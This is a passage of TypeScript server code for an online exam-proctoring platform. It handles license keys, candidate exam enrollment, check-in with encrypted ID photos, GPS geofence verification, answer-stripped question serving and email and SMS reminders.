  const plan = db.data!.plans.find((p) => p.id === planId);
  if (!plan) return res.status(400).json({ error: "That plan doesn't exist." });
  const key: LicenseKey = {
    id: nanoid(10), code: generateLicenseCode(), planId, note, maxRedemptions,
    redeemedByTenantIds: [], expiresAt: expiresAt ?? null, createdAt: now(), createdBySuperAdminId: superAdmin.id,
  };
  db.data!.licenseKeys.push(key);
  await db.upsert("licenseKeys", key);
  await recordSuperAdminAudit(req, "superadmin.license_key.created", `${key.code} (${plan.name})`);
  res.status(201).json({ key });
});

app.post("/api/super-admin/license-keys/:id/revoke", requireSuperAdminOwner, async (req, res) => {
  const key = db.data!.licenseKeys.find((k) => k.id === req.params.id);
  if (!key) return res.status(404).json({ error: "Not found." });
  key.revokedAt = now();
  await db.upsert("licenseKeys", key);
  await recordSuperAdminAudit(req, "superadmin.license_key.revoked", key.code);
  res.json({ key });
});

/** Read-only lookup — used both to validate a code before it's actually
 *  applied (e.g. during tenant creation, before the tenant exists to redeem
 *  against) and as the first half of applyLicenseKeyRedemption below. */
function findRedeemableLicenseKey(code: string): { error: string } | { key: LicenseKey; plan: Plan } {
  const key = db.data!.licenseKeys.find((k) => k.code.toUpperCase() === code.trim().toUpperCase());
  if (!key) return { error: "That license key wasn't found." };
  if (key.revokedAt) return { error: "That license key has been revoked." };
  if (key.expiresAt && key.expiresAt < now()) return { error: "That license key has expired." };
  if (key.redeemedByTenantIds.length >= key.maxRedemptions) return { error: "That license key has already been fully redeemed." };
  const plan = db.data!.plans.find((p) => p.id === key.planId);
  if (!plan) return { error: "This key's plan no longer exists." };
  return { key, plan };
}

/** Actually marks a key redeemed against a tenant — call only after the
 *  tenant is guaranteed to exist (findRedeemableLicenseKey alone is safe to
 *  call speculatively; this mutates and must not be). */
function applyLicenseKeyRedemption(key: LicenseKey, tenantId: string): void {
  key.redeemedByTenantIds.push(tenantId);
}

app.post("/api/super-admin/tenants/:id/redeem-license", requireSuperAdminOwner, validate(licenseKeyRedeemSchema), async (req, res) => {
  const tenant = db.data!.tenants.find((t) => t.id === req.params.id);
  if (!tenant) return res.status(404).json({ error: "Not found." });
  const result = findRedeemableLicenseKey(req.body.code);
  if ("error" in result) return res.status(400).json(result);
  applyLicenseKeyRedemption(result.key, tenant.id);
  tenant.planId = result.plan.id;
  tenant.licenseStatus = "active";
  await db.upsert("tenants", tenant);
  await db.upsert("licenseKeys", result.key);
  await recordSuperAdminAudit(req, "superadmin.license_key.redeemed", `${result.key.code} → ${tenant.name} (${result.plan.name})`);
  res.json({ tenant, plan: result.plan });
});

// ---------------------------------------------------------------- EXAMS (candidate)
app.get("/api/exams", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  // Candidates only ever see PUBLISHED exams. Each published exam is auto-enrolled
  // for the candidate (a registration is created lazily) so it appears in their
  // panel the moment an admin publishes it. Drafts/unpublished exams never show.
  const published = db.data!.exams.filter((e) => e.tenantId === user.tenantId && e.status === "published" && !e.practice);
  const created: Registration[] = [];
  const items: ExamListItem[] = [];
  const orgSettings = user.tenantId ? getOrgSettings(user.tenantId) : null;

  // Look this student's rows up once, instead of re-scanning every table for every
  // published exam (that was exams × rows work on a request every student makes).
  const myRegs = new Map<string, Registration>();
  for (const r of db.data!.registrations) if (r.candidateId === user.id && !myRegs.has(r.examId)) myRegs.set(r.examId, r);
  const publishedIds = new Set(published.map((e) => e.id));
  const questionCounts = new Map<string, number>();
  for (const q of db.data!.questions) if (publishedIds.has(q.examId)) questionCounts.set(q.examId, (questionCounts.get(q.examId) ?? 0) + 1);
  const myRegIds = new Set([...myRegs.values()].map((r) => r.id));
  const latestAttempt = new Map<string, Attempt>();
  for (const a of db.data!.attempts) {
    if (!myRegIds.has(a.registrationId)) continue;
    const cur = latestAttempt.get(a.registrationId);
    if (!cur || a.startedAt > cur.startedAt) latestAttempt.set(a.registrationId, a);
  }

  for (const exam of published) {
    let registration = myRegs.get(exam.id);
    // "assigned" exams are only visible to candidates an admin has assigned.
    // "open" exams auto-enroll every candidate on first view.
    if (!registration) {
      if (exam.enrollment === "assigned") continue;
      registration = {
        id: nanoid(10),
        tenantId: user.tenantId,
        examId: exam.id,
        candidateId: user.id,
        status: "registered",
        approval: orgSettings?.autoConfirmEnrollment ? "confirmed" : "pending",
        scheduledStart: null,
        systemCheckPassed: false,
        createdAt: now(),
      };
      db.data!.registrations.push(registration);
      myRegs.set(exam.id, registration);
      created.push(registration);
    }
    items.push({ registration, exam: examForStudent(exam), attempt: latestAttempt.get(registration.id) ?? null, questionCount: questionCounts.get(exam.id) ?? 0 });
  }

  // Persist ONLY the registrations just created. This used to call db.write(), which
  // deletes and re-inserts every row of every table — and every student triggers it
  // the first time they see a newly published exam, so a class opening the page at once
  // queued hundreds of whole-database rewrites behind each other.
  for (const reg of created) await db.upsert("registrations", reg);
  items.sort((a, b) => b.exam.createdAt.localeCompare(a.exam.createdAt));
  res.json({ items });
});

app.get("/api/exams/:registrationId", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const registration = db.data!.registrations.find(
    (r) => r.id === req.params.registrationId && r.candidateId === user.id,
  );
  if (!registration) return res.status(404).json({ error: "Registration not found." });
  const exam = db.data!.exams.find((e) => e.id === registration.examId)!;
  const questionCount = db.data!.questions.filter((q) => q.examId === exam.id).length;
  const totalPoints = db.data!.questions
    .filter((q) => q.examId === exam.id)
    .reduce((s, q) => s + q.points, 0);
  res.json({ registration, exam: examForStudent(exam), questionCount, totalPoints });
});

// ---------------------------------------------------------------- CHECK-IN
app.post("/api/registrations/:id/checkin", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const reg = db.data!.registrations.find((r) => r.id === req.params.id && r.candidateId === user.id);
  if (!reg) return res.status(404).json({ error: "Registration not found." });
  // Exams are taken on a computer: a phone or tablet can't check in (the page shows a message instead; this is the server's own refusal).
  if (isMobileUserAgent(req.get("user-agent"))) return res.status(403).json({ error: MOBILE_EXAM_BLOCKED_MESSAGE, mobileBlocked: true });
  const exam = db.data!.exams.find((e) => e.id === reg.examId);
  // Real enforcement, not just a client-side nag: a candidate can't check in
  // without the correct code once an exam requires it, even by calling this
  // endpoint directly. Not meant as an access-control barrier (the code is
  // already visible in the check-in response) — it's a deliberate "confirm
  // you're starting the right exam, right now" step.
  if (exam?.lockdown?.requireExamCode) {
    const submitted = typeof req.body?.examCode === "string" ? req.body.examCode.trim().toUpperCase() : "";
    const expected = (exam.code || "").trim().toUpperCase();
    if (!submitted || submitted !== expected) {
      return res.status(400).json({ error: "That exam code doesn't match — check with your proctor and try again." });
    }
  }
  reg.systemCheckPassed = true;
  if (typeof req.body?.studentRef === "string") reg.studentRef = req.body.studentRef.trim();
  if (req.body?.accepted) reg.rulesAcceptedAt = now();
  if (typeof req.body?.verificationPhoto === "string" && req.body.verificationPhoto.startsWith("data:image/")) {
    reg.verificationPhoto = encryptString(req.body.verificationPhoto.slice(0, 300_000));
  }
  if (typeof req.body?.idDocumentPhoto === "string" && req.body.idDocumentPhoto.startsWith("data:image/")) {
    reg.idDocumentPhoto = encryptString(req.body.idDocumentPhoto.slice(0, 600_000));
  }
  if (Array.isArray(req.body?.roomScan)) {
    reg.roomScanPhotos = (req.body.roomScan as unknown[])
      .filter((s): s is string => typeof s === "string" && s.startsWith("data:image/"))
      .slice(0, 8)
      .map((s) => encryptString(s.slice(0, 200_000)));
  }
  if (reg.status === "registered") reg.status = "checked_in";
  if (!reg.checkedInAt) reg.checkedInAt = now();
  await db.upsert("registrations", reg);
  res.json({ registration: reg });
});

function classifyUserAgent(ua: string | undefined): { browser: string | null; os: string | null } {
  if (!ua) return { browser: null, os: null };
  let browser: string | null = null;
  if (/Edg\//.test(ua)) browser = "Edge";
  else if (/OPR\//.test(ua)) browser = "Opera";
  else if (/Chrome\//.test(ua)) browser = "Chrome";
  else if (/Firefox\//.test(ua)) browser = "Firefox";
  else if (/Safari\//.test(ua) && /Version\//.test(ua)) browser = "Safari";
  let os: string | null = null;
  if (/Windows/.test(ua)) os = "Windows";
  else if (/Android/.test(ua)) os = "Android";
  else if (/iPhone|iPad|iOS/.test(ua)) os = "iOS";
  else if (/Mac OS X/.test(ua)) os = "macOS";
  else if (/Linux/.test(ua)) os = "Linux";
  return { browser, os };
}

/** Entry-verification GPS check, run once at check-in before an attempt exists.
 *  Approved locations live on exam.lockdown.geofenceCenters — inside ANY one passes.
 *  Continuous (post-start) monitoring is a later phase; this only gates "Start Exam". */
app.post("/api/registrations/:id/geofence-check", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const reg = db.data!.registrations.find((r) => r.id === req.params.id && r.candidateId === user.id);
  if (!reg) return res.status(404).json({ error: "Registration not found." });
  const exam = db.data!.exams.find((e) => e.id === reg.examId);
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const ld = exam.lockdown;
  if (!ld?.requireGeofence) return res.status(400).json({ error: "This exam does not require location verification." });

  const { browser, os } = classifyUserAgent(req.get("user-agent"));
  const deviceId = typeof req.body?.deviceId === "string" ? req.body.deviceId.slice(0, 100) : null;
  const base = {
    id: nanoid(), registrationId: reg.id, attemptId: null, examId: exam.id, candidateId: user.id,
    ipAddress: req.ip ?? null, deviceId, browser, operatingSystem: os, at: now(),
  } as const;

  // The browser couldn't get a GPS fix at all — no coordinates to check.
  const clientError = req.body?.clientError;
  if (clientError === "GPS_DISABLED" || clientError === "GPS_PERMISSION_DENIED") {
    const log: GeofenceLog = { ...base, lat: null, lng: null, accuracy: null, distanceMeters: null, nearestCenterLabel: null, insideGeofence: false, eventType: clientError };
    await geofenceStore.add(log);
    return res.json({
      allowed: false, distanceMeters: null, nearestCenter: null,
      reason: clientError === "GPS_DISABLED"
        ? "Location services are turned off. Please enable GPS before continuing."
        : "Location permission is required to take this examination. Please enable location services.",
    });
  }

  const lat = Number(req.body?.lat);
  const lng = Number(req.body?.lng);
  const accuracy = req.body?.accuracy == null ? null : Number(req.body.accuracy);
  if (!Number.isFinite(lat) || !Number.isFinite(lng) || lat < -90 || lat > 90 || lng < -180 || lng > 180) {
    return res.status(400).json({ error: "Invalid coordinates." });
  }

  const centers = ld.geofenceCenters ?? [];
  const minAccuracy = ld.geofenceMinAccuracyM ?? 20;
  const result = nearestGeofence(lat, lng, centers);

  let eventType: GeofenceLog["eventType"] = "ENTRY";
  let allowed = true;
  let reason: string | null = null;
  if (centers.length === 0) {
    allowed = false; eventType = "DENIED"; reason = "No approved locations are configured for this exam yet. Contact your administrator.";
  } else if (accuracy != null && accuracy > minAccuracy) {
    allowed = false; eventType = "LOW_ACCURACY"; reason = "Unable to verify your exact location. Please move to an open area and try again.";
  } else if (!result.inside) {
    allowed = false; eventType = "DENIED"; reason = "You're outside every approved examination area for this exam.";
  }

  const log: GeofenceLog = {
    ...base, lat, lng, accuracy, distanceMeters: result.distanceMeters,
    nearestCenterLabel: result.center?.label ?? null, insideGeofence: allowed, eventType,
  };
  await geofenceStore.add(log);

  res.json({ allowed, distanceMeters: result.distanceMeters, nearestCenter: result.center?.label ?? null, reason });
});

/** Continuous-monitoring GPS checkpoint reported by the candidate's browser DURING a
 *  proctored, geofenced exam (Phase 2 — vs. the one-time entry check above). Tracks
 *  how long the candidate has been outside every approved area and, once the exam's
 *  configured grace period elapses, applies its exit policy (see applyGeofencePolicy). */
app.post("/api/attempts/:id/geofence-ping", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.candidateId === user.id);
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  if (attempt.status === "submitted") return res.json({ ok: true, ignored: "submitted" });
  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  const ld = exam?.lockdown;
  if (!exam || !ld?.requireGeofence || !ld.geofenceContinuousMonitoring) {
    return res.status(400).json({ error: "Continuous location monitoring is not enabled for this exam." });
  }

  const { browser, os } = classifyUserAgent(req.get("user-agent"));
  const deviceId = typeof req.body?.deviceId === "string" ? req.body.deviceId.slice(0, 100) : null;
  const base = {
    id: nanoid(), registrationId: attempt.registrationId, attemptId: attempt.id, examId: exam.id, candidateId: user.id,
    ipAddress: req.ip ?? null, deviceId, browser, operatingSystem: os, at: now(),
  } as const;
  const grace = ld.geofenceGraceSeconds ?? 120;
  const policy = ld.geofenceExitPolicy ?? "warn";

  let allowed: boolean;
  let distanceMeters: number | null = null;
  let nearestCenter: string | null = null;
  let eventType: GeofenceLog["eventType"];
  let lat: number | null = null, lng: number | null = null, accuracy: number | null = null;

  const clientError = req.body?.clientError;
  if (clientError === "GPS_DISABLED" || clientError === "GPS_PERMISSION_DENIED") {
    allowed = false; eventType = clientError;
  } else {
    lat = Number(req.body?.lat);
    lng = Number(req.body?.lng);
    accuracy = req.body?.accuracy == null ? null : Number(req.body.accuracy);
    if (!Number.isFinite(lat) || !Number.isFinite(lng) || lat < -90 || lat > 90 || lng < -180 || lng > 180) {
      return res.status(400).json({ error: "Invalid coordinates." });
    }
    const centers = ld.geofenceCenters ?? [];
    const minAccuracy = ld.geofenceMinAccuracyM ?? 20;
    const result = nearestGeofence(lat, lng, centers);
    distanceMeters = result.distanceMeters;
    nearestCenter = result.center?.label ?? null;
    if (centers.length === 0) { allowed = false; eventType = "DENIED"; }
    else if (accuracy != null && accuracy > minAccuracy) { allowed = false; eventType = "LOW_ACCURACY"; }
    else { allowed = result.inside; eventType = result.inside ? "ENTRY" : "EXIT"; }
  }

  const log: GeofenceLog = { ...base, lat, lng, accuracy, distanceMeters, nearestCenterLabel: nearestCenter, insideGeofence: allowed, eventType };
  await geofenceStore.add(log);

  if (allowed) {
    // Returning inside clears the outside-clock and reverses any auto-applied policy
    // (auto-pause resumes and returns the elapsed time; a lock releases). A manual
    // proctor pause is left untouched — only a geofence-triggered pause auto-resumes.
    if (attempt.geofenceOutsideSince) {
      attempt.geofenceOutsideSince = null;
      attempt.geofenceLocked = false;
      if (attempt.geofencePauseAuto && attempt.paused) {
        attempt.pausedMs = (attempt.pausedMs ?? 0) + Math.max(0, Date.now() - new Date(attempt.pausedAt ?? now()).getTime());
        attempt.paused = false; attempt.pausedAt = null; attempt.geofencePauseAuto = false;
      }
      await db.upsert("attempts", attempt);
    }
    return res.json({ allowed: true, distanceMeters, nearestCenter, reason: null, outsideSince: null, graceSeconds: grace, policy });
  }

  if (!attempt.geofenceOutsideSince) {
    attempt.geofenceOutsideSince = now();
    await proctorStore.add({ id: nanoid(10), attemptId: attempt.id, type: "geofence_exit", severity: "warning", message: "Left every approved examination area.", at: now() });
  }
  await db.upsert("attempts", attempt);
  await applyGeofencePolicy(attempt, exam);

  res.json({
    allowed: false, distanceMeters, nearestCenter,
    reason: "You're outside every approved examination area for this exam.",
    outsideSince: attempt.geofenceOutsideSince, graceSeconds: grace, policy,
  });
});

/** A proctor/facilitator confirms (or clears) that a candidate's photo-ID matches them. */
// Batch 7 of the permission migration (see test/permissions.test.ts):
// monitor.view covers the STAFF-gated reads, monitor.control the STAFF-gated
// intervention actions (facilitator's bundle was widened to include it, to
// match the real gate on pause/terminate/message/etc.). The aggregate
// integrity dashboard is GRADERS-only, so it uses results.view instead.
app.post("/api/admin/registrations/:id/verify-id", requirePermission("monitor.control"), async (req, res) => {
  const actor = currentUser(req)!;
  const reg = db.data!.registrations.find((r) => r.id === req.params.id && r.tenantId === actor.tenantId);
  if (!reg) return res.status(404).json({ error: "Registration not found." });
  const verified = req.body?.verified !== false;
  reg.idVerified = verified;
  reg.idVerifiedBy = verified ? actor.name : null;
  reg.idVerifiedAt = verified ? now() : null;
  await db.upsert("registrations", reg);
  const who = db.data!.users.find((u) => u.id === reg.candidateId);
  await recordAudit(req, verified ? "identity.verified" : "identity.unverified", who ? `${who.name} <${who.email}>` : reg.candidateId);
  res.json({ registration: reg });
});

// ---------------------------------------------------------------- ATTEMPTS

/** Full Question objects served to an attempt, in served order (legacy attempts → all exam questions). */
function servedQuestions(attempt: Attempt): Question[] {
  const all = db.data!.questions.filter((q) => q.examId === attempt.examId);
  if (!attempt.questionIds?.length) return all;
  const byId = new Map(all.map((q) => [q.id, q] as const));
  return attempt.questionIds.map((id) => byId.get(id)).filter((q): q is Question => !!q);
}

/** Public (answer-stripped) questions for an attempt, with the served option order. */
function servedPublicQuestions(attempt: Attempt): PublicQuestion[] {
  return servedQuestions(attempt).map((q) => {
    const base: PublicQuestion = {
      id: q.id, type: q.type, prompt: q.prompt,
      options: attempt.optionOrders?.[q.id] ?? q.options,
      points: q.points,
      sectionId: q.sectionId ?? null,
    };
    // Type-specific answer-key stripping/projection, as a function so
    // media_comprehension can reuse whatever its answerFormat already
    // projects (its options are ONLY revealed if the format needs them —
    // no answer keys leak either way).
    const projectByType = (t: Question["type"]): Partial<PublicQuestion> => {
      if (t === "code") return { codeLanguage: q.codeLanguage ?? "python", starterCode: q.starterCode ?? "", testCases: q.testCases ?? [] };
      // Matching: serve the left prompts (answer aligns to these) + the shuffled rights as options.
      if (t === "matching") return { matchPrompts: (q.matchPairs ?? []).map((p) => p.left), options: attempt.optionOrders?.[q.id] ?? (q.matchPairs ?? []).map((p) => p.right) };
      // Ordering: serve the shuffled items as options.
      if (t === "ordering") return { options: attempt.optionOrders?.[q.id] ?? (q.sequence ?? []) };
      if (t === "cloze") return { blankCount: (q.blanks ?? []).length };
      if (t === "hotspot") return { imageUrl: q.imageUrl };
      // Parameterized: substitute this attempt's frozen values into the prompt {name} markers.
      if (t === "parameterized") {
        const vals = attempt.paramValues?.[q.id];
        return { prompt: vals ? substituteParams(q.prompt, vals) : q.prompt, paramValues: vals };
      }
      return {};
    };
    if (q.type === "media_comprehension") {
      return {
        ...base,
        ...projectByType(q.answerFormat ?? "essay"),
        mediaKind: q.mediaKind,
        // Never the raw asset — a URL through the authenticated, ownership-checked
        // per-attempt media endpoint (see GET /api/attempts/:id/media/:assetId).
        mediaUrls: (q.mediaAssetIds ?? []).map((id) => `/api/attempts/${attempt.id}/media/${id}`),
        mediaExternalUrl: q.mediaExternalUrl,
        mediaConfig: q.mediaConfig,
        answerFormat: q.answerFormat,
        passageText: q.mediaKind === "passage" ? q.passageText : undefined,
        passageGroupId: q.passageGroupId,
      };
    }
    return { ...base, ...projectByType(q.type) };
  });
}

/** Replace {name} markers in a prompt with this attempt's frozen variable values. */
function substituteParams(template: string, vars: Record<string, number>): string {
  return template.replace(/\{(\w+)\}/g, (m, name: string) => (name in vars ? String(vars[name]) : m));
}

/** Parse a file-upload answer payload {name,type,data} for grader download. */
function parseFileUpload(value: string | undefined): { name: string; type: string; data: string } | null {
  if (!value) return null;
  try { const o = JSON.parse(value); if (o && typeof o.data === "string") return { name: String(o.name ?? "file"), type: String(o.type ?? ""), data: String(o.data) }; }
  catch { /* ignore */ }
  return null;
}
/** Parse a JSON-array answer value (matching / ordering / cloze) for display. */
function jsonArr(value: string | undefined): string[] {
  try { const a = JSON.parse((value ?? "").trim() || "[]"); return Array.isArray(a) ? a.map((x) => (x == null ? "" : String(x))) : []; }
  catch { return []; }
}
/** Human-readable correct answer for a review row. */
function displayCorrect(q: Question): string {
  switch (q.type) {
    case "multi_select": return (q.correctAnswers ?? []).join(", ");
    case "matching": return (q.matchPairs ?? []).map((p) => `${p.left} → ${p.right}`).join("; ");
    case "ordering": return (q.sequence ?? []).join(" → ");
    case "cloze": return (q.blanks ?? []).map((b) => b[0] ?? "").join(" | ");
    case "hotspot": return "Correct region on the image";
    case "media_comprehension": { const fmt = q.answerFormat; return fmt ? displayCorrect({ ...q, type: fmt }) : ""; }
    default: return q.correctAnswer;
  }
}
/** Human-readable candidate answer for a review row. */
function displayAnswer(q: Question, value: string | undefined): string {
  const v = value ?? "";
  switch (q.type) {
    case "multi_select": return parseMultiValue(v).join(", ");
    case "matching": { const a = jsonArr(v); return (q.matchPairs ?? []).map((p, i) => `${p.left} → ${a[i] || "—"}`).join("; "); }
    case "ordering": return jsonArr(v).join(" → ");
    case "cloze": return jsonArr(v).map((s) => s || "—").join(" | ");
    case "hotspot": { try { const o = JSON.parse(v || "{}"); return Number.isFinite(o.x) ? `Clicked (${Math.round(o.x)}%, ${Math.round(o.y)}%)` : ""; } catch { return ""; } }
    case "file_upload": { try { const o = JSON.parse(v || "{}"); return o.name ? String(o.name) : (v ? "File uploaded" : ""); } catch { return v ? "File uploaded" : ""; } }
    case "media_comprehension": { const fmt = q.answerFormat; return fmt ? displayAnswer({ ...q, type: fmt }, v) : v; }
    default: return v;
  }
}

/** Grace window (minutes) after the scheduled start within which a candidate may still begin. */
const LATE_GRACE_MIN = 30;

/** Scheduled start (ISO) for a registration, or null if the exam isn't scheduled. */
function scheduledStartIso(reg: Registration | undefined, exam: Exam | undefined): string | null {
  return reg?.scheduledStart || exam?.availableFrom || null;
}

/** Effective results-hold deadline (ISO or null): an explicit resultsReleaseAt
 *  wins; otherwise results are held until the exam's Scheduler window closes,
 *  so a fast finisher can't see (and leak) their score/answers to candidates
 *  still testing within the same availability window. */
function resultsHeldUntil(exam: { resultsReleaseAt?: string | null; availableUntil?: string | null } | null | undefined): string | null {
  return exam?.resultsReleaseAt ?? exam?.availableUntil ?? null;
}

/** Hard deadline (epoch ms) for an in-progress attempt.
 *  When the exam is scheduled, the countdown is a FIXED window anchored to the
 *  scheduled start (everyone shares the same end time; a late joiner gets less
 *  time). Unscheduled exams fall back to start+duration. Capped by the exam close. */
function attemptDeadlineMs(attempt: Attempt): number {
  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  const reg = db.data!.registrations.find((r) => r.id === attempt.registrationId);
  const schedIso = scheduledStartIso(reg, exam);
  const anchorIso = schedIso ?? attempt.startedAt;
  const base = deadlineMs(anchorIso, attempt.durationMinutes, exam?.availableUntil ?? null);
  // Paused time is returned to the candidate: add accumulated pause + any current pause.
  let paused = attempt.pausedMs ?? 0;
  if (attempt.paused && attempt.pausedAt) paused += Math.max(0, Date.now() - new Date(attempt.pausedAt).getTime());
  // Accessibility accommodation: this student gets extra time on every exam.
  const cand = db.data!.users.find((u) => u.id === attempt.candidateId);
  const extra = Math.max(0, cand?.accommodationsExtraMinutes ?? 0) * 60_000;
  return base + paused + extra;
}

// ── Automatic notifications (best-effort; logged in mock mode, sent via SMTP in prod) ──
async function notifyResultReleased(attempt: Attempt) {
  const u = db.data!.users.find((x) => x.id === attempt.candidateId);
  const exam = db.data!.exams.find((e) => e.id === attempt.examId);
  if (!u || exam?.practice) return;
  const title = exam?.title ?? "your examination";
  const resultUrl = `${env.appUrl}/attempts/${attempt.id}/result`;
  const tpl = renderEmailTemplate("results.released", { name: u.name, examTitle: title });
  const scoreLabel = `${attempt.score}% — ${attempt.passed ? "Passed ✓" : "Not passed"}`;
  const text =
    `Hi ${u.name},\n\n${tpl.introText}\n` +
    `Score: ${scoreLabel}\n\n` +
    `View the full breakdown at ${resultUrl}${attempt.passed ? "\nYour certificate is also available to download." : ""}\n\n— Oriole`;
  const html = buildHtml(
    `<p style="margin:0 0 12px;font-size:15px;color:#111827"><strong>Hi ${esc(u.name)},</strong></p>
     <p style="margin:0 0 16px">${tpl.introHtml}</p>
     <table role="presentation" cellpadding="0" cellspacing="0" style="background:#f9fafb;border:1px solid #e5e7eb;border-radius:6px;padding:14px 18px;margin:0 0 20px;width:100%">
       <tr><td style="font-size:13px;color:#6b7280;padding-bottom:4px">Score</td></tr>
       <tr><td style="font-size:22px;font-weight:700;color:${attempt.passed ? "#059669" : "#dc2626"}">${attempt.score}%</td></tr>
       <tr><td style="font-size:13px;font-weight:600;color:${attempt.passed ? "#059669" : "#dc2626"};padding-top:4px">${attempt.passed ? "Passed" : "Not passed"}</td></tr>
     </table>
     ${attempt.passed ? `<p style="margin:0 0 16px;font-size:13px;color:#374151">Your certificate is available to download from the portal.</p>` : ""}
     ${ctaButton("View full result", resultUrl)}`,
    u.email,
  );
  try { await sendMail(u.email, tpl.subject, text, html); } catch { /* best-effort */ }
}

async function notifyRegistered(reg: Registration) {
  const u = db.data!.users.find((x) => x.id === reg.candidateId);
  const exam = db.data!.exams.find((e) => e.id === reg.examId);
  if (!u || exam?.practice) return;
  const whenIso = reg.scheduledStart || exam?.availableFrom || null;
  const when = whenIso ? new Date(whenIso).toLocaleString() : "the scheduled time";
  const title = exam?.title ?? "your examination";
  const portalUrl = `${env.appUrl}/portal`; // students sign in at the portal, not the staff /login
  const subject = `You're confirmed — ${title}`;
  const text =
    `Hi ${u.name},\n\nYou're confirmed to sit "${title}". It opens ${when}.\n\n` +
    `Sign in ahead of time to run your system check so you're ready to start.\n${portalUrl}\n\n— Oriole`;
  const html = buildHtml(
    `<p style="margin:0 0 12px;font-size:15px;color:#111827"><strong>Hi ${esc(u.name)},</strong></p>
     <p style="margin:0 0 16px">You are confirmed to sit <strong>${esc(title)}</strong>.</p>
     <table role="presentation" cellpadding="0" cellspacing="0" style="background:#f9fafb;border:1px solid #e5e7eb;border-radius:6px;padding:14px 18px;margin:0 0 20px;width:100%">
       <tr><td style="font-size:13px;color:#6b7280;padding-bottom:4px">Opens</td></tr>
       <tr><td style="font-size:15px;font-weight:700;color:#111827">${when}</td></tr>
     </table>
     <p style="margin:0 0 4px;font-size:13px;color:#6b7280">Sign in ahead of time to run your system check (camera, microphone, network) so you're ready to start.</p>
     ${ctaButton("Go to my exams", portalUrl)}`,
    u.email,
  );
  try { await sendMail(u.email, subject, text, html); } catch { /* best-effort */ }
}

/** Notify a batch of newly-confirmed registrations one after another (never all at
 *  once — a class of 200 would otherwise open 200 SMTP sends in the same tick).
 *  Meant to be called with `void` so the admin's request returns immediately;
 *  each send is already best-effort and logged to the outbox. */
async function notifyRegisteredMany(regs: Registration[]) {
  for (const reg of regs) {
    try { await notifyRegistered(reg); } catch { /* best-effort */ }
  }
}

/** Puts students into the class named on their profile (making the class if the school has none by that name) and saves what
 *  changed. `classNames` makes classes that have no student yet. Never throws: a hiccup here must not fail a sign-in or an import. */
async function autoPlaceInClasses(tenantId: string | null | undefined, students: { id: string; studentClass?: string }[], classNames: string[] = []) {
  try {
    const r = placeStudentsInClasses(db.data!, tenantId ?? undefined, students, now(), classNames);
    for (const c of r.changedClasses) await db.upsert("classes", c);
    for (const reg of r.registrations) await db.upsert("registrations", reg);
    if (r.registrations.length) void notifyRegisteredMany(r.registrations);
    return r;
  } catch (e) {
    logger.error({ err: e }, "auto-placing students into classes failed");
    return null;
  }
}

/** The class names in a student roster become classes right away (so they show up before anyone has signed in), and a student on
 *  the roster who already has an account joins the class the roster gives them. */
async function classesFromRoster(tenantId: string, entries: { email: string; studentClass?: string }[]) {
  const withClass = entries.filter((e) => e.studentClass?.trim());
  const existing = withClass.flatMap((e) => {
    const u = db.data!.users.find((x) => x.tenantId === tenantId && x.role === "candidate" && x.email.toLowerCase() === e.email.toLowerCase());
    return u ? [{ id: u.id, studentClass: e.studentClass }] : [];
  });
  return autoPlaceInClasses(tenantId, existing, withClass.map((e) => e.studentClass!));
}

/** Periodic sweep: send 24h / 1h "starting soon" reminders once each, per confirmed upcoming exam. */
async function sendExamReminders() {
  const nowMs = Date.now();
  for (const reg of db.data!.registrations) {
    if (reg.approval !== "confirmed" || reg.status === "submitted") continue;
    const exam = db.data!.exams.find((e) => e.id === reg.examId);
    if (!exam || exam.practice) continue;
    const startIso = reg.scheduledStart || exam.availableFrom;
    if (!startIso) continue;
    const hoursUntil = (new Date(startIso).getTime() - nowMs) / 3_600_000;
    if (hoursUntil <= 0) continue;
    const u = db.data!.users.find((x) => x.id === reg.candidateId);
    if (!u) continue;
    const sent = reg.remindersSent ?? [];
    const fire = async (tag: string, label: string) => {
      if (sent.includes(tag)) return false;
      const when = new Date(startIso).toLocaleString();
      const portalUrl = `${env.appUrl}/portal`;
      const tpl = renderEmailTemplate("exam.reminder", { name: u.name, examTitle: exam.title, label });
      const text = `Hi ${u.name},\n\n${tpl.introText}\nMake sure you're ready and run your system check beforehand.\n${portalUrl}\n\n— Oriole`;
      const html = buildHtml(
        `<p style="margin:0 0 12px;font-size:15px;color:#111827"><strong>Hi ${esc(u.name)},</strong></p>
         <p style="margin:0 0 16px">${tpl.introHtml}</p>
         <table role="presentation" cellpadding="0" cellspacing="0" style="background:#f9fafb;border:1px solid #e5e7eb;border-radius:6px;padding:14px 18px;margin:0 0 20px;width:100%">
           <tr><td style="font-size:13px;color:#6b7280;padding-bottom:4px">Starts at</td></tr>
           <tr><td style="font-size:15px;font-weight:700;color:#111827">${when}</td></tr>
         </table>
         <p style="margin:0 0 4px;font-size:13px;color:#6b7280">Run your system check (camera, microphone, network) before signing in to make sure you're ready to start.</p>
         ${ctaButton("Go to my exams", portalUrl)}`,
        u.email,
      );
      try { await sendMail(u.email, tpl.subject, text, html); } catch { /* best-effort */ }
      // Optional SMS/WhatsApp reminder (only when enabled in settings, a provider is configured, and the student has a phone).
      if (reg.tenantId && (getOrgSettings(reg.tenantId).smsReminders ?? false) && smsEnabled() && u.phone) {
        const phoneNumber = decryptString(u.phone);
        if (phoneNumber) {
          try { await sendSms(phoneNumber, `Oriole: "${exam.title}" starts ${label} (${new Date(startIso).toLocaleString()}). Run your system check beforehand.`); } catch { /* best-effort */ }
        }
      }
      sent.push(tag);
      return true;
    };
    let changed = false;
    if (hoursUntil <= 1) changed = await fire("1h", "in under an hour");
    else if (hoursUntil <= 24) changed = await fire("24h", "within 24 hours");
    if (changed) { reg.remindersSent = sent; await db.upsert("registrations", reg); }
  }
}

/** Build the admin summary digest over the trailing `sinceMs`, for one tenant. Returns null if no activity. */
function buildDigest(tenantId: string, sinceMs: number, periodLabel: string): { subject: string; text: string; html: string } | null {
  const since = new Date(sinceMs).toISOString();
  const examOf = (id: string) => db.data!.exams.find((e) => e.id === id && e.tenantId === tenantId);
